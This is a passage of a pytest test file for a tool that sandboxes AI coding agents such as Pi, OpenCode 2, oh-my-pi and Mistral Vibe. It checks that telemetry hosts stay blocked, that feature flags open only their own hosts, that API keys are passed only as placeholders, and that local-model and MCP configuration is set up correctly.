        with pytest.raises(ValueError, match=why):
            pm.run(agent_args=args)
    pm.run(agent_args=["-p", "--", "update the readme"])  # a word of the task is no subcommand
    pm.run("--pi-enable", "packages", agent_args=["install", "npm:@x/y"])
    assert pm.plan("--with", "codex")["companions"] == ["codex"]  # a layer of the team image since 0.1.98
    assert "experimental" not in pm.plan()["pi"]
    assert "live-tested" not in pm.run().err


@pi_scenario
def pi_telemetry_is_never_switchable(pm):
    """The user's rule: Pi's telemetry is always off. With every feature on and --telemetry on the variable and the
    proxy's refusals of its paths (also on pi.dev, opened by model-catalog and updates) hold; what would hide them is
    refused."""
    every = ",".join(PI_MODULE.FEATURES)
    plan = pm.plan("--pi-enable", every, "--telemetry", "on")
    assert plan["pi"]["telemetry"]["switchable"] is False
    assert "radius.pi.dev" not in plan["https_hosts"]
    run = pm.run("--pi-enable", every, "--telemetry", "on")
    for key, value in PI_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    rules = [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
             if rule["id"].startswith("telemetry-pi-")]
    listed = lambda value: value if isinstance(value, list) else [value]  # noqa: E731
    assert {(host, path) for rule in rules for host in listed(rule["host"]) for path in listed(rule["path"])} >= {
        ("pi.dev", "/api/report-install/**"), ("radius.pi.dev", "/v1/bug-reports/**")}
    assert all(rule["decision"] == "deny" for rule in rules)
    pm.refused("--no-inspect", "pi.dev", match="telemetry")
    pm.refused("--no-inspect", "radius.pi.dev", match="telemetry")
    pm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@pi_scenario
def pi_gets_the_mcp_servers_through_its_extension(pm):
    run = pm.run("--mcp", "demo")
    servers = pi_extension(run)["servers"]
    assert [server["name"] for server in servers] == ["demo"]
    assert servers[0]["config"]["args"] == s.mcp_bridge_args("demo") and servers[0]["config"]["exposure"] == "direct"
    assert servers[0]["config"]["timeout"] >= 60 and "--mcp-config" not in run.config["command"]


@pi_scenario
def pi_model_effort_skip_permissions_and_api_keys(pm):
    """--model as Pi's own, --effort as its --thinking, -D adds nothing (Pi asks before nothing), an Anthropic key as
    a placeholder."""
    run = pm.run("--model", "anthropic/claude-sonnet-4-5", "--effort", "high", "--dangerously-skip-permissions")
    command = run.config["command"]
    assert command[1:] == ["--model", "anthropic/claude-sonnet-4-5", "--thinking", "high"]
    pm.refused("--effort", "huge", match="--effort for pi is one of")
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    run = pm.run("--api-key", "api.anthropic.com=ANTHROPIC_API_KEY")
    assert run.env["ANTHROPIC_API_KEY"] != os.environ["GOOSE_FAKE_BOT"], "a placeholder, the key on the wire only"


@pi_scenario
def pi_with_a_local_model(pm):
    """--llm: the provider sandbox-ai's extension registers (OpenAI chat completions at the server's /v1 URL, the
    placeholder as key, the model's context window), --model sandbox-ai/MODEL, the loop guard's instructions and
    turn limit; nothing in the HOME."""
    if pm.backend == "bwrap":
        llm_endpoint(pm, url="http://10.0.0.5:11434", contexts={"qwen3:8b": 32768})
    else:
        llm_endpoint(pm, url="http://127.0.0.1:11434", contexts={"qwen3:8b": 32768})
    plan = pm.plan("--llm", "gpu", "--llm-param", "loop_guard=on")
    assert plan["llm"]["config"].startswith("/etc/pi/sandbox-ai.json") and plan["llm"]["api"] == "openai-chat"
    run = pm.run("--llm", "gpu", "--llm-param", "loop_guard=on")
    command = run.config["command"]
    assert command[command.index("--model") + 1] == "sandbox-ai/qwen3:8b"
    extension = pi_extension(run)
    provider = extension["provider"]
    assert provider["id"] == "sandbox-ai" and provider["config"]["baseUrl"] == plan["llm"]["agent_url"]
    assert provider["config"]["apiKey"] == PLACEHOLDER and provider["config"]["api"] == "openai-completions"
    assert provider["config"]["models"][0]["id"] == "qwen3:8b"
    assert provider["config"]["models"][0]["contextWindow"] == 32768, "the model's real context window"
    assert extension["instructions"] and extension["steps"] > 0, "the loop guard"
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed)
    assert not any(path.startswith(".pi/") and path.endswith("models.json") for path in run.home_files)


@pi_scenario
def pi_login_is_its_auth_json(pm):
    """Pi's /login: its auth.json (OpenCode's form), from sandbox-ai's own store (sandbox-ai login pi) or a file of
    the human's, into the sandbox's HOME at ~/.pi/agent/auth.json; a file of another form is no login of Pi's."""
    assert s.AUTH_TARGETS["pi"] == ".pi/agent/auth.json" and "pi" not in s.NO_LOGIN_AGENTS
    document = json.dumps({"anthropic": {"type": "oauth", "access": "a", "refresh": "r", "expires": 1}})
    login = pm.private_file("pi-auth.json", document)
    assert pm.plan("--auth-file", str(login))["auth_mode"] == "file"
    assert pm.run("--auth-file", str(login)).auth == (document, 0o600)
    target = s.auth_store("pi") / s.AUTH_TARGETS["pi"]
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_text(document)
    target.chmod(0o600)
    assert s.store_login("pi") and s.store_sources("pi") == [(target, ".pi/agent/auth.json")]
    assert not s.login_document_ok("pi", {"anthropic": {"token": "x"}})


@pi_scenario
def pi_presets_start(pm):
    """Pi (default), Coding with Pi (Anthropic's API by its key, PyPI, npm, GitHub) and Pi with a local model (only
    the server): a dry run and a whole start each."""
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    assert pm.plan("--preset", "default-pi")["https_hosts"] == ["api.anthropic.com"]
    plan = pm.plan("--preset", "coding-pi")
    assert "api.anthropic.com" in plan["https_hosts"] and "pypi.org" in plan["https_hosts"]
    assert "pi.dev" not in plan["https_hosts"]
    command = pm.run("--preset", "coding-pi").config["command"]
    assert command[command.index("--model") + 1].startswith("anthropic/")
    if pm.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = pm.plan("--preset", "pi-local-llm")
    assert plan["https_hosts"] == []
    run = pm.run("--preset", "pi-local-llm")
    assert pi_extension(run)["provider"]["config"]["baseUrl"] == "http://127.0.0.1:1234/v1"
    assert run.config["command"][run.config["command"].index("--model") + 1] == "sandbox-ai/qwen/qwen3-coder-30b"


@pytest.mark.parametrize("scenario", list(QWEN))
def test_qwen(scenario, qm):
    QWEN[scenario](qm)


@pytest.mark.parametrize("scenario", list(DSH))
def test_dsh(scenario, dm):
    DSH[scenario](dm)


@pytest.mark.parametrize("scenario", list(GOOSE))
def test_goose(scenario, gm):
    GOOSE[scenario](gm)


@pytest.mark.parametrize("scenario", list(OPENHANDS))
def test_openhands(scenario, om):
    OPENHANDS[scenario](om)


@pytest.mark.parametrize("scenario", list(LETTA))
def test_letta(scenario, lm):
    LETTA[scenario](lm)


# --- OpenCode 2 (experimental): its variables, its configuration layer, its features, telemetry, local models -------

OPENCODE2, opencode2_scenario = scenarios()
OPENCODE2_MODULE = s.load_opencode2_module()


def opencode2_content(run):
    """OPENCODE_CONFIG_CONTENT of the start: the layer above every file of OpenCode 2's."""
    return json.loads(run.env["OPENCODE_CONFIG_CONTENT"])


@opencode2_scenario
def opencode2_starts_quiet_with_its_layer(om2):
    """A plain start: OpenCode's own provider host (opencode.ai, as for OpenCode 1), the image of its own, no update
    check and no catalog download, the telemetry variables set, its configuration layer with the update switches, its
    shared background service off in the HOME, opencode2 itself as the command; the proxy refuses bun.report,
    opentunnel.xyz and the update check's path."""
    plan = om2.plan()
    assert plan["https_hosts"] == ["opencode.ai"] and plan["image"] == "localhost/opencode2-sandbox:latest"
    assert "experimental" not in plan["opencode2"] and plan["opencode2"]["enabled"] == []
    assert set(plan["opencode2"]["off"]) == set(OPENCODE2_MODULE.FEATURES)
    assert plan["opencode2"]["version"] == OPENCODE2_MODULE.VERSION and plan["opencode2"]["background_service"] is False
    run = om2.run()
    assert run.env["OPENCODE_DISABLE_AUTOUPDATE"] == "1" and run.env["OPENCODE_DISABLE_MODELS_FETCH"] == "1"
    for key, value in OPENCODE2_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    assert "OPENCODE_PERMISSION" not in run.env and "OPENCODE_CONFIG" not in run.env
    assert opencode2_content(run) == {"update": "disable", "autoupdate": False}
    assert json.loads(run.home_text[OPENCODE2_MODULE.SERVICE_FILE]) == {"disabled": True}
    command = run.config["command"]
    assert command[0].endswith("opencode2") and command[1:] == []
    denied = goose_denied(run)
    assert "bun.report" in denied and "opentunnel.xyz" in denied and "opencode.ai" in denied
    assert "live-tested" not in run.err


@opencode2_scenario
def opencode2_features_open_only_their_hosts(om2):
    """--opencode2-enable: each feature's hosts pinned like --allow-host and its variables no longer set; the update
    check's path is no longer refused with updates; widening is a weakening option."""
    plan = om2.plan("--opencode2-enable", "models-catalog")
    assert plan["https_hosts"] == ["opencode.ai", "models.opencode.ai"]
    run = om2.run("--opencode2-enable", "models-catalog,updates")
    assert "OPENCODE_DISABLE_MODELS_FETCH" not in run.env and "OPENCODE_DISABLE_AUTOUPDATE" not in run.env
    assert opencode2_content(run) == {"update": "notify"}
    assert not [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
                if rule["id"].startswith("opencode2-updates-")]
    plan = om2.plan("--opencode2-enable", "plugins", "--opencode2-enable", "web-search")
    assert "registry.npmjs.org" in plan["https_hosts"] and "mcp.exa.ai" in plan["https_hosts"]
    om2.run("--opencode2-enable", "plugins", agent_args=["plugin", "add", "opencode-acme-plugin"])
    om2.refused("--opencode2-enable", "telemetry", match="not an OpenCode 2 feature")
    om2.refused("--opencode2-enable", "updates", "--offline", match="needs the network")
    om2.refused("--opencode2-enable", "plugins", "--mode", "high", match="widens the security mode high")


@opencode2_scenario
def opencode2_refuses_what_it_cannot_do_here(om2):
    """OpenCode 1's options, an argument that installs OpenCode or a plugin without its feature, remote pairing and a
    server off the loopback; rules for its own tools hold through sandbox-ai's V2 plugin (the mode paranoid starts);
    a real start needs no opt-in."""
    run = om2.run("--mode", "paranoid", "--no-keep")
    assert json.loads(run.env["OPENCODE_CONFIG_CONTENT"])["plugins"] == ["/etc/opencode2/sandbox-ai-hooks"]
    assert run.managed["opencode2"]["sandbox-ai-hooks/server.js"] and run.config["hooks"]["agent"] == "opencode2"
    for args, why in ((["upgrade"], "new review"), (["uninstall"], "read-only"),
                      (["plugin", "add", "x"], "--opencode2-enable plugins"), (["pair", "--remote", "--yes"], "internet"),
                      (["serve", "--hostname", "0.0.0.0"], "loopback only")):
        with pytest.raises(ValueError, match=why):
            om2.run(agent_args=args)
    om2.run(agent_args=["run", "--", "upgrade the readme"])  # a word of the task is no subcommand
    om2.run(agent_args=["serve", "--hostname", "127.0.0.1", "--port", "4096"])
    om2.run(agent_args=["plugin", "list"])
    local = om2.private_file("opencode.jsonc", "{}")
    om2.refused("--local-config", str(local), match="requires OpenCode")


@opencode2_scenario
def opencode2_telemetry_is_never_switchable(om2):
    """The user's rule: OpenCode 2's telemetry is always off. With every feature on and --telemetry on the plan opens
    no telemetry host; the variables and the proxy's refusals hold; what would open or hide them is refused."""
    every = ",".join(OPENCODE2_MODULE.FEATURES)
    plan = om2.plan("--opencode2-enable", every, "--telemetry", "on")
    for host in plan["https_hosts"]:
        assert not OPENCODE2_MODULE.telemetry_hosts_in([host]), host
    assert plan["opencode2"]["telemetry"]["switchable"] is False
    assert plan["opencode2"]["telemetry"]["blocked_hosts"] == list(OPENCODE2_MODULE.TELEMETRY_HOSTS)
    run = om2.run("--opencode2-enable", every, "--telemetry", "on")
    for key, value in OPENCODE2_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    assert {"bun.report", "opentunnel.xyz"} <= set(goose_denied(run, "telemetry-opencode2-") +
                                                   goose_denied(run, "opencode2-never-"))
    om2.refused("--allow-host", "bun.report", match="telemetry is always off")
    om2.refused("--allow-domain", "bun.report", match="telemetry is always off")
    om2.refused("--allow-host", "opentunnel.xyz", match="telemetry is always off")
    om2.refused("--no-inspect", "bun.report", match="telemetry")
    om2.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")
    om2.monkeypatch.setenv("DO_NOT_TRACK", "0")
    om2.monkeypatch.setenv("OTEL_SDK_DISABLED", "false")
    run = om2.run("--env", "DO_NOT_TRACK", "--env", "OTEL_SDK_DISABLED")
    assert run.env["DO_NOT_TRACK"] == "1" and run.env["OTEL_SDK_DISABLED"] == "true", "--env never undoes them"


@opencode2_scenario
def opencode2_gets_the_mcp_servers_as_direct_tools(om2):
    run = om2.run("--mcp", "demo")
    servers = opencode2_content(run)["mcp"]["servers"]
    assert list(servers) == ["demo"] and servers["demo"]["codemode"] is False
    assert servers["demo"]["command"] == ["python3", *s.mcp_bridge_args("demo")]
    assert servers["demo"]["timeout"]["execution"] == s.mcp_tool_timeouts(run.a)["demo"] * 1000
    assert "--mcp-config" not in run.config["command"]


@opencode2_scenario
def opencode2_model_skip_permissions_and_api_keys(om2):
    """--model in its configuration layer (its TUI has no model option), -D an allow-all rule there (it has no
    OPENCODE_PERMISSION), an Anthropic key as a placeholder; no --effort."""
    run = om2.run("--model", "anthropic/claude-sonnet-4-5", "--dangerously-skip-permissions")
    content = opencode2_content(run)
    assert content["model"] == "anthropic/claude-sonnet-4-5"
    assert content["permissions"] == [{"action": "*", "resource": "*", "effect": "allow"}]
    assert run.config["command"][1:] == [] and "OPENCODE_PERMISSION" not in run.env
    om2.refused("--effort", "high", match="--effort")
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    run = om2.run("--api-key", "api.anthropic.com=ANTHROPIC_API_KEY")
    assert run.env["ANTHROPIC_API_KEY"] != os.environ["GOOSE_FAKE_BOT"], "a placeholder, the key on the wire only"


@opencode2_scenario
def opencode2_with_a_local_model(om2):
    """--llm: OpenCode 1's provider file (the v1 shape OpenCode 2 reads) without compaction.prune, read-only in
    /etc/opencode2 through OPENCODE_CONFIG with the loop guard's instructions beside it; the model in its configuration
    layer, which no project file overrides; nothing in the HOME."""
    if om2.backend == "bwrap":
        llm_endpoint(om2, url="http://10.0.0.5:11434")
    else:
        llm_endpoint(om2, url="http://127.0.0.1:11434")
    plan = om2.plan("--llm", "gpu", "--llm-param", "loop_guard=on")
    assert plan["llm"]["config"] == "/etc/opencode2/sandbox-ai-llm.json" and plan["llm"]["api"] == "openai-chat"
    run = om2.run("--llm", "gpu", "--llm-param", "loop_guard=on", "--dangerously-skip-permissions")
    assert run.env["OPENCODE_CONFIG"] == OPENCODE2_MODULE.LLM_CONFIG == "/etc/opencode2/sandbox-ai-llm.json"
    assert "OPENCODE_PERMISSION" not in run.env
    assert ("dst=/etc/opencode2,ro" if om2.backend == "podman" else "/opencode2 /etc/opencode2") in run.joined
    assert opencode2_content(run)["model"] == "llm-gpu/qwen3:8b"
    config = json.loads(run.managed["opencode2"]["sandbox-ai-llm.json"])
    assert config["model"] == "llm-gpu/qwen3:8b" and config["provider"]["llm-gpu"]["npm"] == "@ai-sdk/openai-compatible"
    assert "prune" not in config.get("compaction", {}) and config["instructions"] == [OPENCODE2_MODULE.LOOP_FILE]
    assert run.managed["opencode2"]["sandbox-ai-loop-guard.md"].strip()
    assert json.loads(run.managed["opencode2"]["sandbox-ai-layer.json"]) == opencode2_content(run)
    assert not [path for path in run.home_files if "sandbox-ai-llm" in path or "loop-guard" in path]
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.home_text)


@opencode2_scenario
def opencode2_presets_start(om2):
    """OpenCode 2 (default), Coding with OpenCode 2 (PyPI, npm, GitHub) and OpenCode 2 with a local model (only the
    server): a dry run and a whole start each."""
    plan = om2.plan("--preset", "default-opencode2")
    assert plan["https_hosts"] == ["opencode.ai"]
    plan = om2.plan("--preset", "coding-opencode2")
    assert {"opencode.ai", "pypi.org", "registry.npmjs.org", "github.com"} <= set(plan["https_hosts"])
    om2.run("--preset", "coding-opencode2")
    if om2.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = om2.plan("--preset", "opencode2-local-llm")
    assert plan["https_hosts"] == [] and plan["llm"]["config"] == "/etc/opencode2/sandbox-ai-llm.json"
    run = om2.run("--preset", "opencode2-local-llm")
    assert opencode2_content(run)["model"] == "llm-ollama/qwen/qwen3-coder-30b"


@pytest.mark.parametrize("scenario", list(OPENCODE2))
def test_opencode2(scenario, om2):
    OPENCODE2[scenario](om2)


@pytest.mark.parametrize("scenario", list(PI))
def test_pi(scenario, pm):
    PI[scenario](pm)

# --- oh-my-pi: its settings layer, plugin and extension, its features, telemetry (every phone-home), --llm, presets ---

OMP, omp_scenario = scenarios()
OMP_MODULE = s.load_omp_module()


def omp_layer(run):
    return json.loads(run.managed["omp"]["sandbox-ai.yml"])


def omp_extension(run):
    return json.loads(run.managed["omp"]["sandbox-ai.json"])


@omp_scenario
def omp_starts_with_sandbox_ai_s_layer_extension_and_plugin(pm):
    """A plain start: no provider host of its own, the telemetry variables and the layer's name set, the layer (every
    phone-home's setting off), the extension and the settings read-only at /etc/omp, omp itself as the command (the
    image's omp loads the layer, the extension and the plugin), the proxy's refusals of its telemetry hosts, its model
    lists and its version check."""
    plan = pm.plan()
    assert plan["https_hosts"] == [] and plan["image"] == "localhost/omp-sandbox:latest"
    assert plan["omp"]["enabled"] == [] and plan["omp"]["approvals"] is False and plan["omp"]["runtime"] == {"bun": "1.4.5"}
    assert set(plan["omp"]["off"]) == set(OMP_MODULE.FEATURES) and plan["omp"]["version"] == OMP_MODULE.VERSION
    run = pm.run()
    for key, value in OMP_MODULE.environment(types.SimpleNamespace(agent="omp", omp_enable=[])).items():
        assert run.env[key] == value, key
    assert run.env["OTEL_SDK_DISABLED"] == "true" and "PI_OFFLINE" not in run.env
    assert ("dst=/etc/omp,ro" if pm.backend == "podman" else "/omp /etc/omp") in run.joined
    assert run.managed["omp"]["sandbox-ai.js"] == OMP_MODULE.EXTENSION_SCRIPT
    layer = omp_layer(run)
    assert layer["dev"] == {"autoqa": False, "autoqaConsent": "denied"} and layer["startup"] == {"checkUpdate": False}
    assert layer["telemetry"] == {"otlpExportEnabled": False} and "modelRoles" not in layer
    assert omp_extension(run) == {}
    command = run.config["command"]
    assert command[0].endswith("omp") and command[1:] == []
    refused = goose_denied(run, "telemetry-omp-")
    assert {"qa.omp.sh", "cloud.stencil.so", "bun.report"} <= set(refused)
    assert set(OMP_MODULE.DISCOVERY_HOSTS) <= set(goose_denied(run, "omp-catalog-"))
    assert "registry.npmjs.org" in goose_denied(run, "omp-updates")


@omp_scenario
def omp_features_open_only_their_hosts(pm):
    """--omp-enable: each feature's hosts pinned like --allow-host, its settings no longer in the layer, its refusals
    lifted."""
    plan = pm.plan("--omp-enable", "updates")
    assert plan["https_hosts"] == ["registry.npmjs.org"] and plan["omp"]["enabled"] == [
        {"feature": "updates", "hosts": ["registry.npmjs.org"]}]
    run = pm.run("--omp-enable", "updates")
    assert "startup" not in omp_layer(run) and "omp-updates" not in " ".join(goose_denied(run, "omp-"))
    run = pm.run("-oh", "model-catalog")
    assert goose_denied(run, "omp-catalog-") == [] and "catalog.stencil.so" in pm.plan("-oh", "model-catalog")["https_hosts"]
    assert "webKeyless" not in omp_layer(pm.run("--omp-enable", "web-search"))["providers"]
    assert pm.plan("--omp-enable", "collab")["https_hosts"] == ["my.omp.sh", "live.omp.sh"]
    assert "skills.omp.sh" in pm.plan("--omp-enable", "packages")["https_hosts"]
    pm.refused("--omp-enable", "autoqa", match="not an oh-my-pi feature")
    pm.refused("--omp-enable", "updates", "--offline", match="needs the network")
    pm.refused("--omp-enable", "packages", "--mode", "high", match="widens the security mode high")


@omp_scenario
def omp_refuses_what_it_cannot_do_here(pm):
    """An argument of a feature that is off, omp updating itself, another settings overlay; rules for its own tools
    hold through sandbox-ai's extension (the mode paranoid starts)."""
    rules = pm.private_file("rules.json", json.dumps({"version": 1, "defaults": {"tool": "ask"}}))
    run = pm.run("--rules", str(rules))
    assert omp_extension(run)["hooks"] == {"rules": True, "modules": []} and run.config["hooks"]["agent"] == "omp"
    for args, why in ((["update"], "read-only"), (["plugin", "install", "x"], "--omp-enable packages"),
                      (["grievances"], "telemetry"), (["--config", "x.yml"], "settings layer"),
                      (["collab"], "--omp-enable collab"), (["stats", "--host", "0.0.0.0"], "loopback")):
        with pytest.raises(ValueError, match=why):
            pm.run(agent_args=args)
    pm.run(agent_args=["-p", "--", "update the readme"])  # a word of the task is no subcommand
    pm.run("--omp-enable", "packages", agent_args=["plugin", "install", "x"])
    assert pm.plan("--with", "codex")["companions"] == ["codex"]


@omp_scenario
def omp_telemetry_is_never_switchable(pm):
    """The user's rule: oh-my-pi's telemetry is always off. With every feature on and --telemetry on the variables, the
    layer and the proxy's refusals of its hosts (also with the others opened) hold; what would hide them is
    refused."""
    every = ",".join(OMP_MODULE.FEATURES)
    plan = pm.plan("--omp-enable", every, "--telemetry", "on")
    assert plan["omp"]["telemetry"]["switchable"] is False
    assert not set(OMP_MODULE.TELEMETRY_HOSTS) & set(plan["https_hosts"])
    run = pm.run("--omp-enable", every, "--telemetry", "on")
    for key, value in OMP_MODULE.TELEMETRY_ENV.items():
        assert run.env[key] == value
    layer = omp_layer(run)
    assert layer["dev"]["autoqa"] is False and layer["spotlight"] == {"experiment": {"enabled": False}}
    assert layer["telemetry"] == {"otlpExportEnabled": False} and layer["collab"] == {"autoStart": "off"}
    rules = [rule for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
             if rule["id"].startswith("telemetry-omp-")]
    listed = lambda value: value if isinstance(value, list) else [value]  # noqa: E731
    assert {host for rule in rules for host in listed(rule["host"])} >= set(OMP_MODULE.TELEMETRY_HOSTS)
    assert all(rule["decision"] == "deny" for rule in rules)
    for host in ("qa.omp.sh", "cloud.stencil.so", "bun.report"):
        pm.refused("--no-inspect", host, match="telemetry")
    pm.refused("--egress-all-allow", "--no-proxy", match="telemetry is always off")


@omp_scenario
def omp_gets_the_mcp_servers_through_its_plugin(pm):
    run = pm.run("--mcp", "demo")
    servers = json.loads(run.managed["omp"]["plugin/mcp.json"])["mcpServers"]
    assert list(servers) == ["demo"] and servers["demo"]["type"] == "stdio"
    assert servers["demo"]["args"] == s.mcp_bridge_args("demo") and "--mcp-config" not in run.config["command"]
    assert json.loads(run.managed["omp"]["plugin/plugin.json"])["name"] == "sandbox-ai"


@omp_scenario
def omp_model_effort_thinking_skip_permissions_and_api_keys(pm):
    """--model as omp's own, --effort as its --thinking, --show-thinking off as --hide-thinking, -D adds nothing (omp
    asks before nothing), an Anthropic key as a placeholder."""
    run = pm.run("--model", "anthropic/claude-sonnet-4-5", "--effort", "high", "--show-thinking", "off",
                 "--dangerously-skip-permissions")
    command = run.config["command"]
    assert command[1:] == ["--hide-thinking", "--model", "anthropic/claude-sonnet-4-5", "--thinking", "high"] or \
        command[1:] == ["--model", "anthropic/claude-sonnet-4-5", "--thinking", "high", "--hide-thinking"], command
    pm.refused("--effort", "huge", match="--effort for omp is one of")
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    run = pm.run("--api-key", "api.anthropic.com=ANTHROPIC_API_KEY")
    assert run.env["ANTHROPIC_API_KEY"] != os.environ["GOOSE_FAKE_BOT"], "a placeholder, the key on the wire only"


@omp_scenario
def omp_with_a_local_model(pm):
    """--llm: the models.yml sandbox-ai writes (OpenAI chat completions at the server's /v1 URL, the placeholder as
    key, the model's context window), every model role the model in the read-only layer, --model sandbox-ai/MODEL,
    the loop guard's instructions and turn limit in the extension."""
    if pm.backend == "bwrap":
        llm_endpoint(pm, url="http://10.0.0.5:11434", contexts={"qwen3:8b": 32768})
    else:
        llm_endpoint(pm, url="http://127.0.0.1:11434", contexts={"qwen3:8b": 32768})
    plan = pm.plan("--llm", "gpu", "--llm-param", "loop_guard=on")
    assert plan["llm"]["config"].startswith("/etc/omp/sandbox-ai.yml") and plan["llm"]["api"] == "openai-chat"
    run = pm.run("--llm", "gpu", "--llm-param", "loop_guard=on")
    command = run.config["command"]
    assert command[command.index("--model") + 1] == "sandbox-ai/qwen3:8b"
    text = run.home_text[".omp/agent/models.yml"]
    assert text.startswith(OMP_MODULE.MODELS_MARK + "\n")
    provider = json.loads(text.split("\n", 1)[1])["providers"]["sandbox-ai"]
    assert provider["baseUrl"] == plan["llm"]["agent_url"] and provider["apiKey"] == PLACEHOLDER
    assert provider["api"] == "openai-completions" and provider["models"][0]["id"] == "qwen3:8b"
    assert provider["models"][0]["contextWindow"] == 32768, "the model's real context window"
    layer = omp_layer(run)
    assert set(layer["modelRoles"].values()) == {"sandbox-ai/qwen3:8b"} and "default" in layer["modelRoles"]
    assert layer["providers"]["streamIdleTimeoutSeconds"] >= 600, "a server of your own is waited for"
    extension = omp_extension(run)
    assert extension["instructions"] and extension["steps"] > 0, "the loop guard"
    assert LLM_KEY not in json.dumps(run.config) + json.dumps(run.managed) + text


@omp_scenario
def omp_has_no_login_of_its_own_to_copy(pm):
    """omp keeps its logins in a database of its own in the sandbox's HOME: nothing of the host's is copied in."""
    assert s.AUTH_TARGETS["omp"] == ".omp/agent/agent.db" and "omp" in s.NO_LOGIN_AGENTS
    assert pm.run().auth is None


@omp_scenario
def omp_presets_start(pm):
    """oh-my-pi (default), Coding with oh-my-pi (Anthropic's API by its key, PyPI, npm, GitHub) and oh-my-pi with a
    local model (only the server): a dry run and a whole start each."""
    s.load_secret_store_module().main(["set", "ANTHROPIC_API_KEY", "--from-env", "GOOSE_FAKE_BOT"],
                                      out=lambda line: None)
    assert pm.plan("--preset", "default-omp")["https_hosts"] == ["api.anthropic.com"]
    plan = pm.plan("--preset", "coding-omp")
    assert "api.anthropic.com" in plan["https_hosts"] and "pypi.org" in plan["https_hosts"]
    assert not set(OMP_MODULE.TELEMETRY_HOSTS) & set(plan["https_hosts"])
    command = pm.run("--preset", "coding-omp").config["command"]
    assert command[command.index("--model") + 1].startswith("anthropic/")
    if pm.backend == "bwrap":
        return  # the host's loopback: Podman only (the start says so)
    endpoint = {"kind": "lmstudio", "url": "http://127.0.0.1:1234", "model": "qwen/qwen3-coder-30b"}
    store = Path(os.environ["HOME"]) / ".config" / "sandbox-ai" / "llm.json"
    store.parent.mkdir(parents=True, exist_ok=True)
    store.write_text(json.dumps({"version": 1, "endpoints": {"ollama": endpoint}}))
    plan = pm.plan("--preset", "omp-local-llm")
    assert plan["https_hosts"] == []
    run = pm.run("--preset", "omp-local-llm")
    provider = json.loads(run.home_text[".omp/agent/models.yml"].split("\n", 1)[1])["providers"]["sandbox-ai"]
    assert provider["baseUrl"] == "http://127.0.0.1:1234/v1"
    assert run.config["command"][run.config["command"].index("--model") + 1] == "sandbox-ai/qwen/qwen3-coder-30b"


@pytest.mark.parametrize("scenario", list(OMP))
def test_omp(scenario, omm):
    OMP[scenario](omm)


# --- Mistral Vibe: its variables (no file), its features, telemetry (every phone-home), --llm, --mcp, presets ---

VIBE, vibe_scenario = scenarios()
VIBE_MODULE = s.load_vibe_module()


def vibe_denied_paths(run):
    """{(host, path)} the proxy's ruleset telemetry refuses in this run (a rule's host and path are lists in proxy.json)."""
    listed = lambda value: value if isinstance(value, list) else [value]  # noqa: E731
    return {(host, path) for source in run.proxy["rules"] if source["name"] == "telemetry" for rule in source["http"]
            if rule["decision"] == "deny" for host in listed(rule["host"]) for path in listed(rule.get("path", "/**"))}


@vibe_scenario
def vibe_starts_with_variables_and_no_file_of_its_own(pm):
    """A plain start: Mistral's API as its provider, every telemetry and lookup variable set, nothing mounted at /etc/vibe
    and nothing written into the HOME's ~/.vibe, vibe itself as the command (the image's `vibe` becomes the terminal
    client), the proxy's refusals of its telemetry hosts, its usage events' path and an organisation's managed config."""
    plan = pm.plan()
    assert plan["https_hosts"] == ["api.mistral.ai"] and plan["image"] == "localhost/vibe-sandbox:latest"
    assert plan["vibe"]["enabled"] == [] and plan["vibe"]["configuration"].startswith("variables")
    assert set(plan["vibe"]["off"]) == set(VIBE_MODULE.FEATURES) and plan["vibe"]["version"] == VIBE_MODULE.VERSION
    run = pm.run()
    for key, value in VIBE_MODULE.environment(types.SimpleNamespace(agent="vibe", vibe_enable=[])).items():
        assert run.env[key] == value, key
    assert run.env["OTEL_SDK_DISABLED"] == "true" and "SENTRY_DSN" not in run.env
    assert "/etc/vibe" not in run.joined and run.managed["vibe"] == {}, "no managed directory"
    assert not [name for name in run.home_files if name.startswith(".vibe/") and name != ".vibe/AGENTS.md"]
    command = run.config["command"]
    assert command[0].endswith("vibe") and command[1:] == []
    refused = goose_denied(run, "telemetry-vibe-")
    assert {"experiments.mistral.services", "o4507101628137472.ingest.de.sentry.io", "ingest.sentry.io"} <= set(refused)
    paths = vibe_denied_paths(run)
    assert ("api.mistral.ai", "/v1/datalake/**") in paths and ("chat.mistral.ai", "/api/v1/code/managed-config/**") in paths
    assert ("api.mistral.ai", "/v1/model-catalog/**") in paths and ("pypi.org", "/simple/mistral-vibe/**") in paths


@vibe_scenario
def vibe_features_open_only_their_hosts_and_set_only_their_variables(pm):
    """--vibe-enable: each feature's hosts pinned like --allow-host, its variables true, its refusals lifted."""
    plan = pm.plan("--vibe-enable", "updates")
